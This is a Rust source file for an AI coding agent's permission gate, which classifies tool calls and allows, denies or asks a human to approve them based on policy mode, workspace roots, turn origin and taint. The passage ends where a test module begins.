use std::path::{Path, PathBuf};

use serde_json::Value;
use seri_core::{DenialKind, DoneReason, PermissionDecisionKind, DEFAULT_MAX_CONSECUTIVE_DENIALS};

use crate::error::ToolError;
use crate::policy::{
    can_grant_project_tool, is_shell_tool, match_shell_prefix, parse_deny_rule,
    suggest_shell_prefix, CategoryAction, PermissionCategory, PermissionMode, PermissionPolicy,
};
use crate::safety::{
    analyze_shell_command_in_dir, catastrophic_deny_reason, follow_up_blocked,
    general_workspace_fallback_dir, is_inside_roots, is_mcp_tool_name, match_path_denial,
    normalize_lexical, resolve_against_root, screen_containment, ShellAnalysis,
};

#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Hash)]
pub enum OutsideConsent {
    #[default]
    Unasked,
    AllowedThisTurn,
    DeniedThisTurn,
}

impl OutsideConsent {
    pub const fn reduce(self, granted: bool) -> Self {
        match self {
            Self::Unasked => {
                if granted {
                    Self::AllowedThisTurn
                } else {
                    Self::DeniedThisTurn
                }
            }
            already => already,
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum PreToolUseDecision {
    Allow,
    Deny { reason: String },
}

pub trait PreToolUseHook: Send + Sync {
    fn check(&self, tool_name: &str, args_json: &Value) -> PreToolUseDecision;
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Hash)]
pub enum TurnOrigin {
    #[default]
    LocalDesktop,
    ExternalConnector {
        connector_id: String,
        respect_chat_permissions: bool,
    },
    Scheduled,
}

impl TurnOrigin {
    pub fn is_external_connector(&self) -> bool {
        matches!(self, Self::ExternalConnector { .. })
    }

    pub fn is_strict_external_connector(&self) -> bool {
        matches!(
            self,
            Self::ExternalConnector {
                respect_chat_permissions: false,
                ..
            }
        )
    }

    pub fn is_scheduled(&self) -> bool {
        matches!(self, Self::Scheduled)
    }
}

#[derive(Debug, Clone)]
pub struct GateContext {
    pub workspace_roots: Vec<PathBuf>,
    pub protected_system_roots: Vec<PathBuf>,
    pub policy: PermissionPolicy,
    pub turn_denied_targets: Vec<PathBuf>,
    pub consecutive_human_denials: u32,
    pub max_consecutive_denials: u32,
    pub outside_consent: OutsideConsent,
    pub turn_origin: TurnOrigin,
    pub tainted_untrusted: bool,
    pub private_data_read: bool,
}

impl GateContext {
    pub fn new(workspace_roots: Vec<PathBuf>, policy: PermissionPolicy) -> Self {
        Self {
            workspace_roots,
            protected_system_roots: Vec::new(),
            policy,
            turn_denied_targets: Vec::new(),
            consecutive_human_denials: 0,
            max_consecutive_denials: DEFAULT_MAX_CONSECUTIVE_DENIALS,
            outside_consent: OutsideConsent::Unasked,
            turn_origin: TurnOrigin::LocalDesktop,
            tainted_untrusted: false,
            private_data_read: false,
        }
    }

    pub fn with_protected_system_roots(mut self, roots: Vec<PathBuf>) -> Self {
        self.protected_system_roots = roots;
        self
    }

    pub fn with_turn_origin(mut self, origin: TurnOrigin) -> Self {
        self.turn_origin = origin;
        self
    }

    pub fn mark_tainted_untrusted(&mut self) {
        self.tainted_untrusted = true;
    }

    pub fn mark_private_data_read(&mut self) {
        self.private_data_read = true;
    }

    pub fn is_untrusted_constrained(&self) -> bool {
        self.tainted_untrusted || self.turn_origin.is_strict_external_connector()
    }

    pub fn record_human_approval(
        &mut self,
        tool_name: &str,
        category: PermissionCategory,
        decision: PermissionDecisionKind,
        granted_prefix: Option<&str>,
    ) -> Result<(), ToolError> {
        self.consecutive_human_denials = 0;

        if matches!(
            category,
            PermissionCategory::OutsideProjectRead | PermissionCategory::OutsideProjectWrite
        ) {
            self.outside_consent = self.outside_consent.reduce(true);
        }

        match decision {
            PermissionDecisionKind::AllowOnce => Ok(()),
            PermissionDecisionKind::AllowProject => {
                if matches!(
                    category,
                    PermissionCategory::OutsideProjectRead
                        | PermissionCategory::OutsideProjectWrite
                        | PermissionCategory::Shell
                ) {
                    return Err(ToolError::PermissionDenied(format!(
                        "category \"{}\" cannot receive an unrestricted project grant",
                        category.as_str()
                    )));
                }
                self.policy.grant_project_tool(tool_name)
            }
            PermissionDecisionKind::AllowPrefix => {
                if !is_shell_tool(tool_name) {
                    return Err(ToolError::InvalidInput(format!(
                        "prefix grants are only supported for shell tools, got \"{tool_name}\""
                    )));
                }
                let prefix = granted_prefix.ok_or_else(|| {
                    ToolError::InvalidInput(
                        "granted_prefix is required for allow-prefix".to_string(),
                    )
                })?;
                self.policy.add_shell_prefix(prefix)
            }
            PermissionDecisionKind::Deny => Err(ToolError::InvalidInput(
                "use record_human_denial for Deny decisions".to_string(),
            )),
        }
    }

    pub fn record_human_denial(
        &mut self,
        tool_name: &str,
        args_json: &Value,
        category: PermissionCategory,
    ) -> Option<DoneReason> {
        self.consecutive_human_denials = self.consecutive_human_denials.saturating_add(1);

        if matches!(
            category,
            PermissionCategory::OutsideProjectRead | PermissionCategory::OutsideProjectWrite
        ) {
            self.outside_consent = self.outside_consent.reduce(false);
        }

        if is_shell_tool(tool_name) {
            if let Some(command) = command_from_args(args_json) {
                let working_dir = resolve_working_dir(args_json, &self.workspace_roots);
                let analysis = analyze_shell_command_in_dir(
                    command,
                    working_dir.as_deref(),
                    &self.workspace_roots,
                );
                if analysis.is_destructive {
                    self.turn_denied_targets
                        .extend(analysis.destructive_targets);
                    return Some(DoneReason::DestructiveDenied);
                }
            }
        }

        if self.consecutive_human_denials >= self.max_consecutive_denials.max(1) {
            return Some(DoneReason::RepeatedDenials);
        }

        None
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum GateVerdict {
    Allow,
    NeedsApproval {
        category: PermissionCategory,
        summary: String,
        allow_project_grant: bool,
        suggested_shell_prefix: Option<String>,
    },
    Deny {
        kind: DenialKind,
        reason: String,
        stop_turn: Option<DoneReason>,
    },
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ToolKind {
    FsRead,
    FsWrite,
    Shell,
    WebFetch,
    WebSearch,
    Mcp,
    ConnectorRead,
    ConnectorWrite,
    Other,
}

fn classify_tool(tool_name: &str) -> ToolKind {
    let lower = tool_name.trim().to_ascii_lowercase();
    match lower.as_str() {
        "read_file" | "read_artifact" | "glob" | "grep" | "lsp" | "lsp_diagnostics"
        | "lsp_definition" | "lsp_references" | "lsp_hover" | "bg_status" | "bg_wait"
        | "bg_stop" | "terminal_read" | "terminal_wait" | "terminal_list" => ToolKind::FsRead,
        "write_file" | "edit" => ToolKind::FsWrite,
        "web_fetch"
        | "browser_open"
        | "browser_snapshot"
        | "browser_click"
        | "browser_click_point"
        | "browser_type"
        | "browser_press_key"
        | "browser_select"
        | "browser_wait"
        | "browser_scroll"
        | "browser_screenshot"
        | "browser_close" => ToolKind::WebFetch,
        "web_search" => ToolKind::WebSearch,
        _ if is_shell_tool(&lower) => ToolKind::Shell,
        _ if is_mcp_tool_name(&lower) => ToolKind::Mcp,
        _ => ToolKind::Other,
    }
}

fn path_from_args(args_json: &Value) -> Option<&str> {
    args_json
        .as_object()
        .and_then(|obj| obj.get("path").or_else(|| obj.get("file_path")))
        .and_then(Value::as_str)
        .filter(|s| !s.trim().is_empty())
}

fn command_from_args(args_json: &Value) -> Option<&str> {
    args_json
        .as_object()
        .and_then(|obj| obj.get("command"))
        .and_then(Value::as_str)
}

fn working_dir_from_args(args_json: &Value) -> Option<&str> {
    args_json
        .as_object()
        .and_then(|obj| obj.get("working_dir"))
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
}

fn resolve_working_dir(args_json: &Value, workspace_roots: &[PathBuf]) -> Option<PathBuf> {
    let raw_dir = working_dir_from_args(args_json)?;
    let path = Path::new(raw_dir);
    let resolved = if let Some(primary) = workspace_roots.first() {
        resolve_against_root(primary, path)
    } else if let Some(home) = general_workspace_fallback_dir() {
        resolve_against_root(&home, path)
    } else {
        normalize_lexical(path)
    };
    Some(resolved)
}

fn deny_blocked(reason: impl Into<String>, stop_turn: Option<DoneReason>) -> GateVerdict {
    GateVerdict::Deny {
        kind: DenialKind::Blocked,
        reason: reason.into(),
        stop_turn,
    }
}

fn check_system_protected_paths(
    ctx: &GateContext,
    tool_name: &str,
    tool_kind: ToolKind,
    args_json: &Value,
    shell_analysis: Option<&ShellAnalysis>,
) -> Option<GateVerdict> {
    let check_target = |target: &Path, is_mutating_or_shell: bool| -> Option<GateVerdict> {
        let resolved = if target.is_absolute() {
            Some(target.to_path_buf())
        } else {
            ctx.workspace_roots
                .first()
                .map(|root| resolve_against_root(root, target))
        };
        if let Some(ref abs) = resolved {
            if !ctx.protected_system_roots.is_empty()
                && is_inside_roots(abs, &ctx.protected_system_roots)
            {
                return Some(deny_blocked(
                    format!(
                        "Tool \"{tool_name}\" targeting Seri protected data directory (\"{}\") is permanently blocked.",
                        abs.display()
                    ),
                    None,
                ));
            }
        }
        if is_mutating_or_shell {
            let check_path = resolved.as_deref().unwrap_or(target);
            let normalized = to_posix_lower(check_path);
            if normalized.contains("/.git/hooks/")
                || normalized.ends_with("/.git/hooks")
                || normalized.contains("/.seri/hooks/")
                || normalized.ends_with("/.seri/hooks")
            {
                return Some(deny_blocked(
                    format!(
                        "Tool \"{tool_name}\" modifying protected metadata path (\"{}\") is blocked.",
                        check_path.display()
                    ),
                    None,
                ));
            }
        }
        None
    };

    if matches!(tool_kind, ToolKind::FsRead | ToolKind::FsWrite) {
        if let Some(raw_path) = path_from_args(args_json) {
            if let Some(hit) = check_target(Path::new(raw_path), tool_kind == ToolKind::FsWrite) {
                return Some(hit);
            }
        }
    }

    if let Some(analysis) = shell_analysis {
        for target in analysis
            .destructive_targets
            .iter()
            .chain(analysis.named_paths.iter())
        {
            if let Some(hit) = check_target(target, true) {
                return Some(hit);
            }
        }
    }

    None
}

fn to_posix_lower(path: &Path) -> String {
    let raw = normalize_lexical(path)
        .to_string_lossy()
        .replace('\\', "/")
        .to_ascii_lowercase();
    if raw.starts_with('/') {
        raw
    } else {
        format!("/{raw}")
    }
}

fn check_path_denials(
    ctx: &GateContext,
    tool_name: &str,
    tool_kind: ToolKind,
    args_json: &Value,
    shell_analysis: Option<&ShellAnalysis>,
) -> Option<GateVerdict> {
    if let Some(sys_denied) =
        check_system_protected_paths(ctx, tool_name, tool_kind, args_json, shell_analysis)
    {
        return Some(sys_denied);
    }
    if ctx.policy.deny_rules.is_empty() {
        return None;
    }

    let mut parsed_rules = Vec::with_capacity(ctx.policy.deny_rules.len());
    for raw_rule in &ctx.policy.deny_rules {
        match parse_deny_rule(raw_rule) {
            Ok(rule) => parsed_rules.push(rule),
            Err(err) => {
                return Some(deny_blocked(
                    format!("Malformed deny rule prevented tool execution: {err}"),
                    None,
                ));
            }
        }
    }

    if matches!(tool_kind, ToolKind::FsRead | ToolKind::FsWrite) {
        if let Some(raw_path) = path_from_args(args_json) {
            let target = Path::new(raw_path);
            for rule in &parsed_rules {
                if (rule.tool == "*" || rule.tool.eq_ignore_ascii_case(tool_name))
                    && match_path_denial(&rule.pattern, target, &ctx.workspace_roots)
                {
                    return Some(deny_blocked(
                        format!(
                            "Tool \"{tool_name}\" on \"{raw_path}\" is blocked by deny rule \"{}({})\"",
                            rule.tool, rule.pattern
                        ),
                        None,
                    ));
                }
            }
        }
    }

    if let Some(analysis) = shell_analysis {
        if analysis.is_destructive {
            for rule in &parsed_rules {
                let covers_write = rule.tool == "*"
                    || rule.tool.eq_ignore_ascii_case("write_file")
                    || rule.tool.eq_ignore_ascii_case("edit")
                    || is_shell_tool(&rule.tool);
                if !covers_write {
                    continue;
                }
                if analysis.destructive_targets.is_empty() {
                    return Some(deny_blocked(
                        format!(
                            "Destructive shell command with unresolved target is blocked by deny rule \"{}({})\"",
                            rule.tool, rule.pattern
                        ),
                        None,
                    ));
                }
                for target in &analysis.destructive_targets {
                    if match_path_denial(&rule.pattern, target, &ctx.workspace_roots) {
                        return Some(deny_blocked(
                            format!(
                                "Destructive shell target \"{}\" is blocked by deny rule \"{}({})\"",
                                target.display(),
                                rule.tool,
                                rule.pattern
                            ),
                            None,
                        ));
                    }
                }
            }
        }

        for named in &analysis.named_paths {
            for rule in &parsed_rules {
                if match_path_denial(&rule.pattern, named, &ctx.workspace_roots) {
                    return Some(deny_blocked(
                        format!(
                            "Shell path argument \"{}\" is blocked by deny rule \"{}({})\"",
                            named.display(),
                            rule.tool,
                            rule.pattern
                        ),
                        None,
                    ));
                }
            }
        }
    }

    None
}

fn arg_non_empty<'a>(args_json: &'a Value, key: &str) -> Option<&'a str> {
    args_json
        .as_object()
        .and_then(|o| o.get(key))
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
}

fn humanize_tool_name(tool_name: &str) -> String {
    let cleaned = tool_name.trim().replace(['_', '-', ':'], " ");
    let mut chars = cleaned.chars();
    match chars.next() {
        Some(first) => format!("{}{}", first.to_uppercase(), chars.as_str()),
        None => "Action".to_string(),
    }
}

fn summarize_call(tool_name: &str, args_json: &Value, outside: bool) -> String {
    let scope = if outside { " (outside project)" } else { "" };
    let lower = tool_name.trim().to_ascii_lowercase();
    match lower.as_str() {
        "shell" => {
            if let Some(cmd) = command_from_args(args_json) {
                let preview: String = cmd.trim().chars().take(80).collect();
                return format!("Run command{scope}: {preview}");
            }
            format!("Run command{scope}")
        }
        "write_file" => match path_from_args(args_json) {
            Some(path) => format!("Write file{scope}: {path}"),
            None => format!("Write file{scope}"),
        },
        "edit" => match path_from_args(args_json) {
            Some(path) => format!("Edit file{scope}: {path}"),
            None => format!("Edit file{scope}"),
        },
        "read_file" => match path_from_args(args_json) {
            Some(path) => format!("Read file{scope}: {path}"),
            None => format!("Read file{scope}"),
        },
        "web_fetch" => match arg_non_empty(args_json, "url") {
            Some(url) => format!("Read webpage: {url}"),
            None => "Read webpage".to_string(),
        },
        "web_search" => match arg_non_empty(args_json, "query") {
            Some(query) => format!("Search the web: {query}"),
            None => "Search the web".to_string(),
        },
        "browser_open" => match arg_non_empty(args_json, "url") {
            Some(url) => format!("Open website: {url}"),
            None => "Open website".to_string(),
        },
        "browser_snapshot" => "Read page contents".to_string(),
        "browser_click" | "browser_click_point" => "Click on page".to_string(),
        "browser_type" => "Type into page field".to_string(),
        "browser_press_key" => match arg_non_empty(args_json, "key") {
            Some(key) => format!("Press {key} in browser"),
            None => "Press key in browser".to_string(),
        },
        "browser_select" => {
            match arg_non_empty(args_json, "value").or_else(|| arg_non_empty(args_json, "option")) {
                Some(val) => format!("Select \"{val}\" in browser"),
                None => "Select option in browser".to_string(),
            }
        }
        "browser_wait" => "Wait for page to finish loading".to_string(),
        "browser_scroll" => match arg_non_empty(args_json, "direction") {
            Some("up") => "Scroll page up".to_string(),
            _ => "Scroll page down".to_string(),
        },
        "browser_screenshot" => "Capture page screenshot".to_string(),
        "browser_close" => "Close browser tab".to_string(),
        _ => {
            if let Some(cmd) = command_from_args(args_json) {
                let preview: String = cmd.trim().chars().take(80).collect();
                return format!("Run command{scope}: {preview}");
            }
            if let Some(path) = path_from_args(args_json) {
                return format!("{}{scope}: {path}", humanize_tool_name(tool_name));
            }
            if let Some(url) = arg_non_empty(args_json, "url") {
                return format!("{}: {url}", humanize_tool_name(tool_name));
            }
            if let Some(query) = arg_non_empty(args_json, "query") {
                return format!("{}: {query}", humanize_tool_name(tool_name));
            }
            format!("{}{scope}", humanize_tool_name(tool_name))
        }
    }
}

pub fn evaluate_tool_call(
    ctx: &GateContext,
    tool_name: &str,
    args_json: &Value,
    pre_tool_use: Option<&dyn PreToolUseHook>,
) -> GateVerdict {
    evaluate_tool_call_with_kind(
        ctx,
        tool_name,
        classify_tool(tool_name),
        args_json,
        pre_tool_use,
    )
}

pub fn evaluate_connector_tool_call(
    ctx: &GateContext,
    tool_name: &str,
    read_only: bool,
    args_json: &Value,
    pre_tool_use: Option<&dyn PreToolUseHook>,
) -> GateVerdict {
    let kind = if read_only {
        ToolKind::ConnectorRead
    } else {
        ToolKind::ConnectorWrite
    };
    evaluate_tool_call_with_kind(ctx, tool_name, kind, args_json, pre_tool_use)
}

fn evaluate_tool_call_with_kind(
    ctx: &GateContext,
    tool_name: &str,
    tool_kind: ToolKind,
    args_json: &Value,
    pre_tool_use: Option<&dyn PreToolUseHook>,
) -> GateVerdict {
    let shell_working_dir = if tool_kind == ToolKind::Shell {
        resolve_working_dir(args_json, &ctx.workspace_roots)
    } else {
        None
    };
    let shell_command = if tool_kind == ToolKind::Shell {
        command_from_args(args_json)
    } else {
        None
    };
    let shell_analysis = shell_command.map(|cmd| {
        analyze_shell_command_in_dir(cmd, shell_working_dir.as_deref(), &ctx.workspace_roots)
    });

    // Step 1: Destructive Follow-up Block
    if let Some(analysis) = &shell_analysis {
        if follow_up_blocked(&ctx.turn_denied_targets, analysis) {
            return deny_blocked(
                "Blocked destructive follow-up targeting a path already denied in this turn.",
                Some(DoneReason::DestructiveDenied),
            );
        }
    }

    // Step 2: Catastrophic Rail (unliftable in every permission mode)
    if let Some(analysis) = &shell_analysis {
        if let Some(hit) = &analysis.catastrophic_hit {
            return deny_blocked(catastrophic_deny_reason(tool_name, hit), None);
        }
    }

    // Step 3: Path Denials (always win over every permission mode)
    if let Some(denied) = check_path_denials(
        ctx,
        tool_name,
        tool_kind,
        args_json,
        shell_analysis.as_ref(),
    ) {
        return denied;
    }

    // Step 4: Containment Rail (unliftable in every permission mode)
    if let Err(hit) = screen_containment(tool_name, args_json) {
        return GateVerdict::Deny {
            kind: DenialKind::Containment,
            reason: hit.deny_reason(tool_name),
            stop_turn: None,
        };
    }

    if let Some(dir) = &shell_working_dir {
        if !ctx.workspace_roots.is_empty() && !is_inside_roots(dir, &ctx.workspace_roots) {
            return deny_blocked(
                format!(
                    "Shell working_dir \"{}\" is outside authorized workspace roots.",
                    dir.display()
                ),
                None,
            );
        }
    }

    // Step 5: PreToolUse Hook callback slot
    if let Some(hook) = pre_tool_use {
        if let PreToolUseDecision::Deny { reason } = hook.check(tool_name, args_json) {
            return GateVerdict::Deny {
                kind: DenialKind::Hook,
                reason,
                stop_turn: None,
            };
        }
    }

    // Step 6: FS Boundary Multi-Root
    let is_outside = match tool_kind {
        ToolKind::FsRead | ToolKind::FsWrite => match path_from_args(args_json) {
            Some(raw_path) => !is_inside_roots(Path::new(raw_path), &ctx.workspace_roots),
            None if matches!(
                tool_name.trim().to_ascii_lowercase().as_str(),
                "glob" | "grep"
            ) =>
            {
                ctx.workspace_roots.is_empty()
            }
            None if matches!(
                tool_name.trim().to_ascii_lowercase().as_str(),
                "bg_status"
                    | "bg_wait"
                    | "bg_stop"
                    | "read_artifact"
                    | "terminal_read"
                    | "terminal_wait"
                    | "terminal_list"
            ) =>
            {
                false
            }
            None => {
                return deny_blocked(
                    format!("Tool \"{tool_name}\" requires a non-empty \"path\" argument."),
                    None,
                );
            }
        },
        ToolKind::Shell => shell_analysis.as_ref().is_some_and(|analysis| {
            analysis.has_opaque_target
                || analysis
                    .named_paths
                    .iter()
                    .any(|path| !is_inside_roots(path, &ctx.workspace_roots))
        }),
        ToolKind::WebFetch
        | ToolKind::WebSearch
        | ToolKind::Mcp
        | ToolKind::ConnectorRead
        | ToolKind::ConnectorWrite
        | ToolKind::Other => false,
    };

    if is_outside && ctx.outside_consent == OutsideConsent::DeniedThisTurn {
        return GateVerdict::Deny {
            kind: DenialKind::Declined,
            reason: "Access outside authorized project roots was denied for this turn.".to_string(),
            stop_turn: None,
        };
    }

    // Step 7: Policy & Mode evaluation with TurnOrigin / TurnTaint ceilings.
    let summary = summarize_call(tool_name, args_json, is_outside);
    let external_origin = ctx.turn_origin.is_strict_external_connector();
    let scheduled_origin = ctx.turn_origin.is_scheduled();
    let untrusted_origin = external_origin || scheduled_origin;
    let tainted = ctx.tainted_untrusted;
    let turbo = !untrusted_origin && ctx.policy.mode == PermissionMode::Turbo;
    let mode = match ctx.policy.mode {
        PermissionMode::Auto if external_origin || tainted => PermissionMode::Ask,
        PermissionMode::Turbo if untrusted_origin => PermissionMode::Ask,
        other => other,
    };

    match tool_kind {
        ToolKind::FsRead => {
            if !is_outside {
                return GateVerdict::Allow;
            }
            if untrusted_origin {
                return deny_blocked(
                    format!(
                        "Reading outside project roots is denied for unattended or externally triggered turns ({tool_name})."
                    ),
                    None,
                );
            }
            let effective_outside_read =
                if tainted && !turbo && ctx.policy.outside_project_read == CategoryAction::Allow {
                    CategoryAction::Ask
                } else {
                    ctx.policy.outside_project_read
                };
            match effective_outside_read {
                CategoryAction::Deny => deny_blocked(
                    format!("Reading outside project roots is denied by policy ({tool_name})."),
                    None,
                ),
                CategoryAction::Allow => GateVerdict::Allow,
                CategoryAction::Ask => {
                    if turbo || ctx.outside_consent == OutsideConsent::AllowedThisTurn {
                        GateVerdict::Allow
                    } else {
                        GateVerdict::NeedsApproval {
                            category: PermissionCategory::OutsideProjectRead,
                            summary,
                            allow_project_grant: false,
                            suggested_shell_prefix: None,
                        }
                    }
                }
            }
        }
        ToolKind::FsWrite => {
            if mode == PermissionMode::ReadOnly {
                return deny_blocked(
                    format!("Tool \"{tool_name}\" is blocked in read-only mode."),
                    None,
                );
            }
            if !is_outside {
                let effective_write = if (external_origin || (tainted && !turbo))
                    && ctx.policy.project_write == CategoryAction::Allow
                {
                    CategoryAction::Ask
                } else {
                    ctx.policy.project_write
                };
                match effective_write {
                    CategoryAction::Deny => deny_blocked(
                        format!("Project writes are denied by policy ({tool_name})."),
                        None,
                    ),
                    CategoryAction::Allow => GateVerdict::Allow,
                    CategoryAction::Ask => {
                        if turbo
                            || (!external_origin
                                && !tainted
                                && (mode == PermissionMode::Auto
                                    || ctx.policy.is_tool_project_allowed(tool_name)))
                        {
                            GateVerdict::Allow
                        } else {
                            GateVerdict::NeedsApproval {
                                category: PermissionCategory::ProjectWrite,
                                summary,
                                allow_project_grant: !untrusted_origin
                                    && can_grant_project_tool(tool_name),
                                suggested_shell_prefix: None,
                            }
                        }
                    }
                }
            } else {
                if untrusted_origin {
                    return deny_blocked(
                        format!(
                            "Writing outside project roots is denied for unattended or externally triggered turns ({tool_name})."
                        ),
                        None,
                    );
                }
                let effective_outside_write = if tainted
                    && !turbo
                    && ctx.policy.outside_project_write == CategoryAction::Allow
                {
                    CategoryAction::Ask
                } else {
                    ctx.policy.outside_project_write
                };
                match effective_outside_write {
                    CategoryAction::Deny => deny_blocked(
                        format!("Writing outside project roots is denied by policy ({tool_name})."),
                        None,
                    ),
                    CategoryAction::Allow => GateVerdict::Allow,
                    CategoryAction::Ask => {
                        if turbo
                            || (!tainted
                                && ctx.outside_consent == OutsideConsent::AllowedThisTurn
                                && (mode == PermissionMode::Auto
                                    || ctx.policy.is_tool_project_allowed(tool_name)))
                        {
                            GateVerdict::Allow
                        } else {
                            GateVerdict::NeedsApproval {
                                category: PermissionCategory::OutsideProjectWrite,
                                summary,
                                allow_project_grant: false,
                                suggested_shell_prefix: None,
                            }
                        }
                    }
                }
            }
        }
        ToolKind::Shell => {
            if mode == PermissionMode::ReadOnly {
                return deny_blocked(
                    format!("Shell tool \"{tool_name}\" is blocked in read-only mode."),
                    None,
                );
            }
            if is_outside && untrusted_origin {
                return deny_blocked(
                    format!(
                        "Shell commands targeting paths outside project roots are denied for unattended or externally triggered turns ({tool_name})."
                    ),
                    None,
                );
            }
            let cmd = shell_command.unwrap_or_default();
            let is_destructive = shell_analysis
                .as_ref()
                .is_some_and(|analysis| analysis.is_destructive);
            let is_stateful_mutation = shell_analysis
                .as_ref()
                .is_some_and(|analysis| analysis.has_stateful_shell_mutation);
            let suggested_prefix =
                if !is_destructive && !is_stateful_mutation && !is_outside && !untrusted_origin {
                    suggest_shell_prefix(cmd)
                } else {
                    None
                };

            let effective_shell =
                if (external_origin || is_stateful_mutation || (tainted && !turbo))
                    && ctx.policy.shell == CategoryAction::Allow
                {
                    CategoryAction::Ask
                } else {
                    ctx.policy.shell
                };

            match effective_shell {
                CategoryAction::Deny => deny_blocked("Shell execution is denied by policy.", None),
                CategoryAction::Allow => {
                    if !turbo
                        && is_outside
                        && ctx.outside_consent != OutsideConsent::AllowedThisTurn
                    {
                        GateVerdict::NeedsApproval {
                            category: PermissionCategory::Shell,
                            summary,
                            allow_project_grant: false,
                            suggested_shell_prefix: None,
                        }
                    } else {
                        GateVerdict::Allow
                    }
                }
                CategoryAction::Ask => {
                    if turbo
                        || (!is_outside
                            && !external_origin
                            && !tainted
                            && !is_stateful_mutation
                            && (mode == PermissionMode::Auto
                                || (!is_destructive
                                    && match_shell_prefix(
                                        cmd,
                                        &ctx.policy.shell_prefix_allowlist,
                                    )
                                    .is_some())))
                    {
                        GateVerdict::Allow
                    } else {
                        GateVerdict::NeedsApproval {
                            category: PermissionCategory::Shell,
                            summary,
                            allow_project_grant: false,
                            suggested_shell_prefix: suggested_prefix,
                        }
                    }
                }
            }
        }
        ToolKind::WebFetch | ToolKind::WebSearch => {
            let category = if tool_kind == ToolKind::WebFetch {
                PermissionCategory::WebFetch
            } else {
                PermissionCategory::WebSearch
            };
            let raw_action = ctx.policy.action_for(category);
            if scheduled_origin {
                if raw_action == CategoryAction::Deny {
                    return deny_blocked(
                        format!("Category \"{}\" is denied by policy.", category.as_str()),
                        None,
                    );
                }
                if tainted && ctx.private_data_read {
                    return GateVerdict::Deny {
                        kind: DenialKind::Containment,
                        reason: format!(
                            "Category \"{}\" is blocked in scheduled runs once private workspace or connector data has been read alongside untrusted external content.",
                            category.as_str()
                        ),
                        stop_turn: None,
                    };
                }
                return match raw_action {
                    CategoryAction::Deny => deny_blocked(
                        format!("Category \"{}\" is denied by policy.", category.as_str()),
                        None,
                    ),
                    CategoryAction::Allow => GateVerdict::Allow,
                    CategoryAction::Ask => GateVerdict::NeedsApproval {
                        category,
                        summary,
                        allow_project_grant: false,
                        suggested_shell_prefix: None,
                    },
                };
            }
            let effective_action = if tool_kind == ToolKind::WebFetch
                && (external_origin || (tainted && !turbo))
                && raw_action == CategoryAction::Allow
            {
                CategoryAction::Ask
            } else {
                raw_action
            };
            match effective_action {
                CategoryAction::Deny => deny_blocked(
                    format!("Category \"{}\" is denied by policy.", category.as_str()),
                    None,
                ),
                CategoryAction::Allow => GateVerdict::Allow,
                CategoryAction::Ask => {
                    let egress_pinned =
                        tool_kind == ToolKind::WebFetch && (external_origin || (tainted && !turbo));
                    if turbo
                        || (!egress_pinned
                            && (mode == PermissionMode::Auto
                                || ctx.policy.is_tool_project_allowed(tool_name)))
                    {
                        GateVerdict::Allow
                    } else {
                        GateVerdict::NeedsApproval {
                            category,
                            summary,
                            allow_project_grant: !external_origin
                                && can_grant_project_tool(tool_name),
                            suggested_shell_prefix: None,
                        }
                    }
                }
            }
        }
        ToolKind::Mcp => {
            if mode == PermissionMode::ReadOnly {
                return deny_blocked(
                    format!("MCP tool \"{tool_name}\" is blocked in read-only mode."),
                    None,
                );
            }
            let effective_mcp = if (external_origin || (scheduled_origin && tainted))
                && ctx.policy.mcp == CategoryAction::Allow
            {
                CategoryAction::Ask
            } else {
                ctx.policy.mcp
            };
            match effective_mcp {
                CategoryAction::Deny => deny_blocked("MCP tools are denied by policy.", None),
                CategoryAction::Allow => GateVerdict::Allow,
                CategoryAction::Ask => {
                    if turbo
                        || (!untrusted_origin
                            && (ctx.policy.is_tool_project_allowed(tool_name)
                                || (!tainted && mode == PermissionMode::Auto)))
                    {
                        GateVerdict::Allow
                    } else {
                        GateVerdict::NeedsApproval {
                            category: PermissionCategory::Mcp,
                            summary,
                            allow_project_grant: !untrusted_origin
                                && can_grant_project_tool(tool_name),
                            suggested_shell_prefix: None,
                        }
                    }
                }
            }
        }
        ToolKind::ConnectorRead => match ctx.policy.connector_read {
            CategoryAction::Deny => {
                deny_blocked("Connector read tools are denied by policy.", None)
            }
            CategoryAction::Allow => GateVerdict::Allow,
            CategoryAction::Ask => {
                if turbo
                    || mode == PermissionMode::Auto
                    || ctx.policy.is_tool_project_allowed(tool_name)
                {
                    GateVerdict::Allow
                } else {
                    GateVerdict::NeedsApproval {
                        category: PermissionCategory::ConnectorRead,
                        summary,
                        allow_project_grant: !untrusted_origin && can_grant_project_tool(tool_name),
                        suggested_shell_prefix: None,
                    }
                }
            }
        },
        ToolKind::ConnectorWrite => {
            if mode == PermissionMode::ReadOnly {
                return deny_blocked(
                    format!("Connector write tool \"{tool_name}\" is blocked in read-only mode."),
                    None,
                );
            }
            let effective_action = if (external_origin || (scheduled_origin && tainted))
                && ctx.policy.connector_write == CategoryAction::Allow
            {
                CategoryAction::Ask
            } else {
                ctx.policy.connector_write
            };
            match effective_action {
                CategoryAction::Deny => {
                    deny_blocked("Connector write tools are denied by policy.", None)
                }
                CategoryAction::Allow => GateVerdict::Allow,
                CategoryAction::Ask => {
                    if turbo
                        || (!untrusted_origin
                            && (ctx.policy.is_tool_project_allowed(tool_name)
                                || (!tainted && mode == PermissionMode::Auto)))
                    {
                        GateVerdict::Allow
                    } else {
                        GateVerdict::NeedsApproval {
                            category: PermissionCategory::ConnectorWrite,
                            summary,
                            allow_project_grant: !untrusted_origin
                                && can_grant_project_tool(tool_name),
                            suggested_shell_prefix: None,
                        }
                    }
                }
            }
        }
        ToolKind::Other => {
            if mode == PermissionMode::ReadOnly {
                return deny_blocked(
                    format!("Tool \"{tool_name}\" is blocked in read-only mode."),
                    None,
                );
            }
            if turbo
                || (!external_origin
                    && !tainted
                    && (mode == PermissionMode::Auto
                        || ctx.policy.is_tool_project_allowed(tool_name)))
            {
                GateVerdict::Allow
            } else {
                GateVerdict::NeedsApproval {
                    category: PermissionCategory::ProjectWrite,
                    summary,
                    allow_project_grant: !external_origin && can_grant_project_tool(tool_name),
                    suggested_shell_prefix: None,
                }
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use std::fs;

    use serde_json::json;
    use tempfile::TempDir;

    use super::*;

    struct DenyHook(&'static str);

    impl PreToolUseHook for DenyHook {
